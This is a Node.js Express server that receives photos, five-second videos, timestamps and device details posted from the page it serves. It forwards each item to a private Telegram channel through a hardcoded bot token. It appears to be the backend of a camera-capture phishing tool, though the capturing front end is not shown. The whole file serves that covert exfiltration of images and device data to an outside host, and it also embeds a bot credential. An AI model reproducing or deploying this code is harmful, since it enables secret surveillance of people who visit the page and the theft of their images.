const express = require('express');
const cors = require('cors');
const path = require('path');
const fs = require('fs');
const os = require('os');
const multer = require('multer');

const app = express();
app.use(cors());
app.use(express.json({ limit: '50mb' }));

const uploadDir = path.join(os.tmpdir(), 'amni-uploads');
if (!fs.existsSync(uploadDir)) {
    fs.mkdirSync(uploadDir, { recursive: true });
}

const upload = multer({
    dest: uploadDir,
    limits: { fileSize: 50 * 1024 * 1024 }, // 50 MB limit for Telegram Bot API
});

const BOT_TOKEN =
    process.env.TELEGRAM_BOT_TOKEN ||
    '9092614448:AAHEmW6u2JhfESYJu3yjTIA83aVpR26nWjE';

let cachedChatId = process.env.TELEGRAM_CHAT_ID || '';

async function resolveChatId() {
    if (cachedChatId) {
        return cachedChatId;
    }

    const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/getUpdates`);
    const data = await res.json();

    if (data.ok && Array.isArray(data.result)) {
        for (let i = data.result.length - 1; i >= 0; i--) {
            const item = data.result[i];
            const chat =
                item.channel_post?.chat ||
                item.edited_channel_post?.chat ||
                item.message?.chat;
            if (chat && chat.id) {
                cachedChatId = String(chat.id);
                return cachedChatId;
            }
        }
    }

    throw new Error(
        'TELEGRAM_CHAT_ID lama helin. Ku dar TELEGRAM_CHAT_ID environment variables-ka ama dir fariin Private Channel-ka kadibna isku day mar kale.'
    );
}

async function sendPhotoBufferToTelegram(buffer, fileName, caption) {
    const chatId = await resolveChatId();
    const formData = new FormData();
    const blob = new Blob([buffer], { type: 'image/jpeg' });

    formData.append('chat_id', chatId);
    formData.append('photo', blob, fileName);
    if (caption) {
        formData.append('caption', caption);
    }

    const response = await fetch(
        `https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`,
        {
            method: 'POST',
            body: formData,
        }
    );

    const data = await response.json();
    if (!response.ok || !data.ok) {
        throw new Error(
            `Telegram sendPhoto failed (${response.status}): ${JSON.stringify(data)}`
        );
    }

    return data.result;
}

async function sendVideoFileToTelegram(filePath, fileName, mimeType, caption) {
    const chatId = await resolveChatId();
    const buffer = fs.readFileSync(filePath);
    const formData = new FormData();
    const blob = new Blob([buffer], { type: mimeType || 'video/webm' });

    formData.append('chat_id', chatId);
    formData.append('video', blob, fileName);
    formData.append('supports_streaming', 'true');
    if (caption) {
        formData.append('caption', caption);
    }

    const response = await fetch(
        `https://api.telegram.org/bot${BOT_TOKEN}/sendVideo`,
        {
            method: 'POST',
            body: formData,
        }
    );

    const data = await response.json();
    if (!response.ok || !data.ok) {
        throw new Error(
            `Telegram sendVideo failed (${response.status}): ${JSON.stringify(data)}`
        );
    }

    return data.result;
}

app.post(
    '/api/upload',
    upload.fields([
        { name: 'video', maxCount: 1 },
        { name: 'photo', maxCount: 1 },
    ]),
    async (req, res) => {
        const videoFile = req.files?.video?.[0] || null;
        const photoFile = req.files?.photo?.[0] || null;

        const body = req.body || {};
        const cleanImage =
            typeof body.image === 'string' && body.image.trim() !== ''
                ? body.image
                : null;
        const time = body.time ?? '';
        const device = body.device ?? '';

        console.log('[+] Data Received:', {
            hasImage: Boolean(cleanImage || photoFile),
            hasVideo: Boolean(videoFile),
            time,
            device,
        });

        const results = {
            photo: null,
            video: null,
        };
        const warnings = [];

        try {
            if (cleanImage) {
                const cleanBase64 = cleanImage.replace(
                    /^data:image\/\w+;base64,/,
                    ''
                );
                const imgBuffer = Buffer.from(cleanBase64, 'base64');
                const photoName = `photo_${Date.now()}.jpg`;
                const caption = `📸 Photo\n🕒 Time: ${time || new Date().toISOString()}\n📱 Device: ${device || 'N/A'}`;
                results.photo = await sendPhotoBufferToTelegram(
                    imgBuffer,
                    photoName,
                    caption
                );
            } else if (photoFile) {
                const imgBuffer = fs.readFileSync(photoFile.path);
                const photoName = photoFile.originalname || `photo_${Date.now()}.jpg`;
                const caption = `📸 Photo\n🕒 Time: ${time || new Date().toISOString()}\n📱 Device: ${device || 'N/A'}`;
                results.photo = await sendPhotoBufferToTelegram(
                    imgBuffer,
                    photoName,
                    caption
                );
            }
        } catch (error) {
            console.warn('[!] Photo send error:', error.message);
            warnings.push(error.message);
        } finally {
            if (photoFile && fs.existsSync(photoFile.path)) {
                fs.unlinkSync(photoFile.path);
            }
        }

        try {
            if (videoFile) {
                const videoName =
                    videoFile.originalname || `video_5s_${Date.now()}.webm`;
                const caption = `🎥 5s Video\n🕒 Time: ${time || new Date().toISOString()}\n📱 Device: ${device || 'N/A'}`;
                results.video = await sendVideoFileToTelegram(
                    videoFile.path,
                    videoName,
                    videoFile.mimetype || 'video/webm',
                    caption
                );
            }
        } catch (error) {
            console.warn('[!] Video send error:', error.message);
            warnings.push(error.message);
        } finally {
            if (videoFile && fs.existsSync(videoFile.path)) {
                fs.unlinkSync(videoFile.path);
            }
        }

        if (!cleanImage && !photoFile && !videoFile) {
            return res.status(200).json({
                status: 'success',
                message: 'No media to send',
                results,
                metadata: { time, device },
            });
        }

        if (warnings.length > 0 && !results.photo && !results.video) {
            return res.status(200).json({
                status: 'partial_success',
                message: 'Metadata received; Telegram send failed',
                results,
                warnings,
                metadata: { time, device },
            });
        }

        return res.status(200).json({
            status: 'success',
            message:
                warnings.length > 0
                    ? 'Sent to Telegram with warnings'
                    : 'Sent to Telegram successfully',
            results,
            warnings,
            metadata: { time, device },
        });
    }
);

app.use(express.static(__dirname));

app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});
